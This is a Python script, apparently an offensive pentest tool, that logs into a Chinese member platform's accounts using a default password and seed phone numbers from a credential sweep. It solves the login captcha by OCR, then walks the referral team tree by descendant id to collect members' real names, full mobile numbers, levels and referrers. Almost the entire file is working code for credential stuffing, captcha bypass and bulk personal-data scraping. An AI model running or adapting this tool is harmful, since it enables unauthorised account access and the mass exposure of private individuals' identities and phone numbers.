#!/usr/bin/env python3
"""CN member-platform team-tree crawler.

Pipeline per seed phone: login (platform default [PWD]) -> POST team endpoint ->
self + sub_users[] (real_name / full mobile / pid / level / group_users) -> save ->
walk the whole subtree with the SAME token via `pid=<any descendant id>` (pure HTTP,
no captcha per node; verified at grandchild / great-grandchild depth), then log in as
children phones only when you need to open a subtree the current token cannot see.
Children without the default [PWD] still get their name+phone saved from the
parent's sub_users; recursion stops only for lack of token.

Queue is deduped on uid AND phone; enqueue only newly-seen nodes. Re-enqueuing
every sub_users row makes parent/child cycles grow the queue without bound —
max-depth is only a backstop, the seen sets are the real gate.

Run with the pentest venv (needs cv2 + ddddocr):
  /root/.venvs/pentest/bin/python3 member_team_tree_crawl.py \
    --base https://target \
    --login-path /api/<uuid>/login \
    --team-path /api/group/statistics \
    --seeds hits.jsonl --[PWD] [PWD] --out tree.jsonl --workers 4

Seeds JSONL: one {"phone": "13xxxxxxxxx"} per line (e.g. hits from a credential sweep).
Captcha: POST {base}/api/captcha -> data.key + data.captcha (data URL). The solver below
assumes a 5-char alnum image; tune THRESH / the filter for other kits.
"""
import argparse, base64, io, json, os, queue, threading, time

import cv2
import ddddocr
import numpy as np
import requests
from PIL import Image

THRESH = 60


def make_session():
    s = requests.Session()
    s.headers.update({'Content-Type': 'application/json'})
    return s


def solve_captcha(sess, base, d2):
    j = sess.post(base + '/api/captcha', json={}, timeout=10).json()['data']
    raw = base64.b64decode(j['captcha'].split(',')[1])
    gray = np.array(Image.open(io.BytesIO(raw)).convert('L'))
    _, bw = cv2.threshold(gray, THRESH, 255, cv2.THRESH_BINARY)
    ok, buf = cv2.imencode('.png', bw)
    cap = ''.join(ch for ch in d2.classification(buf.tobytes()) if ch.isalnum())
    return cap, j['key']


def login(sess, base, login_path, phone, [PWD], d2):
    for _ in range(5):
        try:
            cap, key = solve_captcha(sess, base, d2)
            if len(cap) != 5:
                continue
            r = sess.post(base + login_path, json={'mobile': phone, '[PWD]': [PWD],
                                                    'captcha': cap, 'captcha_key': key}, timeout=12)
            t = r.text
        except Exception:
            continue
        if '图形验证码' in t:
            continue
        if '"token"' in t:
            return r.json()['data']['token']
        return None
    return None


def fetch_team(sess, base, team_path, token, page_size=100):
    h = {'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json'}
    out, page = {}, 1
    while True:
        try:
            d = sess.post(base + team_path, json={'page': page, 'page_size': page_size},
                          headers=h, timeout=12).json().get('data') or {}
        except Exception:
            break
        if page == 1:
            out['self'] = d.get('self') or {}
        subs = d.get('sub_users') or []
        out.setdefault('subs', []).extend(subs)
        if len(subs) < page_size:
            break
        page += 1
    return out


def fetch_team_by_pid(sess, base, team_path, token, pid, page_size=100):
    """Any descendant under the same token: pid=<descendant id> returns that
    node's own sub_users — measured at grandchild and great-grandchild depth, so
    the gate is 'inside my subtree', not 'direct child only'. int is required —
    a string pid returns msg.err_param; pid=self / pid=uplink / pid=outsider
    returns '超出查看限制'."""
    h = {'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json'}
    out, page = [], 1
    while True:
        try:
            d = sess.post(base + team_path, json={'pid': int(pid), 'page': page, 'page_size': page_size},
                          headers=h, timeout=12).json().get('data') or {}
        except Exception:
            break
        subs = d.get('sub_users') or []
        out.extend(subs)
        if len(subs) < page_size:
            break
        page += 1
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True)
    ap.add_argument('--login-path', required=True)
    ap.add_argument('--team-path', default='/api/group/statistics')
    ap.add_argument('--seeds', required=True)
    ap.add_argument('--[PWD]', default='[PWD]')
    ap.add_argument('--out', default='tree.jsonl')
    ap.add_argument('--max-depth', type=int, default=8)
    ap.add_argument('--workers', type=int, default=4)
    args = ap.parse_args()

    seen = set()
    seen_phone = set()
    if os.path.exists(args.out):
        for line in open(args.out):
            try:
                r = json.loads(line)
                seen.add(str(r.get('uid')))
                m = str(r.get('mobile') or '')
                if len(m) == 11 and m.isdigit():
                    seen_phone.add(m)
            except Exception:
                pass

    seeds = []
    for line in open(args.seeds):
        try:
            d = json.loads(line)
        except Exception:
            continue
        if d.get('kind', 'hit') != 'hit':
            continue
        ph = str(d.get('phone') or '')
        if len(ph) == 11 and ph.isdigit():
            seeds.append(ph)

    lock = threading.Lock()
    q = queue.Queue()
    for ph in seeds:
        q.put((ph, 0))

    def save(u, depth, src):
        uid = str(u.get('id'))
        if not uid or uid in seen:
            return False
        seen.add(uid)
        m = str(u.get('mobile') or '')
        if len(m) == 11 and m.isdigit():
            seen_phone.add(m)
        rec = {'uid': uid, 'name': u.get('real_name'), 'mobile': u.get('mobile'), 'pid': u.get('pid'),
               'level': u.get('level'), 'group_users': u.get('group_users'), 'depth': depth, 'src': src,
               'created_at': u.get('created_at'), 'recommend_user': u.get('recommend_user')}
        with lock:
            with open(args.out, 'a') as f:
                f.write(json.dumps(rec, ensure_ascii=False) + '\n')
        return True

    def enqueue(phone, depth):
        ph = str(phone or '')
        if len(ph) != 11 or not ph.isdigit():
            return
        if ph in seen_phone:
            return
        seen_phone.add(ph)
        q.put((ph, depth))

    def worker():
        sess = make_session()
        d2 = ddddocr.DdddOcr(show_ad=False, beta=True)
        while True:
            try:
                phone, depth = q.get_nowait()
            except queue.Empty:
                return
            if depth > args.max_depth:
                continue
            tok = login(sess, args.base, args.login_path, phone, args.[PWD], d2)
            if not tok:
                continue
            t = fetch_team(sess, args.base, args.team_path, tok)
            save(t.get('self') or {}, depth, 'login')
            subs = t.get('subs') or []
            for u in subs:
                save(u, depth + 1, 'sub')
            # Same token walks the whole subtree by pid: one HTTP call per node,
            # no captcha. Child logins are only needed for subtrees this token
            # cannot see (its uplink/siblings), which the next sweep seed covers.
            visited = {str(u.get('id')) for u in subs if u.get('id')}
            bfs = queue.Queue()
            for u in subs:
                if u.get('group_users') and u.get('id'):
                    bfs.put((u.get('id'), depth + 1))
            nodes = 0
            while not bfs.empty() and nodes < 5000:
                pid, d = bfs.get()
                nodes += 1
                for g in fetch_team_by_pid(sess, args.base, args.team_path, tok, pid):
                    save(g, d + 1, 'pid')
                    gid = str(g.get('id') or '')
                    if gid and gid not in visited:
                        visited.add(gid)
                        bfs.put((g.get('id'), d + 1))

    ths = [threading.Thread(target=worker) for _ in range(args.workers)]
    for t in ths:
        t.start()
    for t in ths:
        t.join()
    print(json.dumps({'tree': len(seen), 'out': args.out}, ensure_ascii=False))


if __name__ == '__main__':
    main()
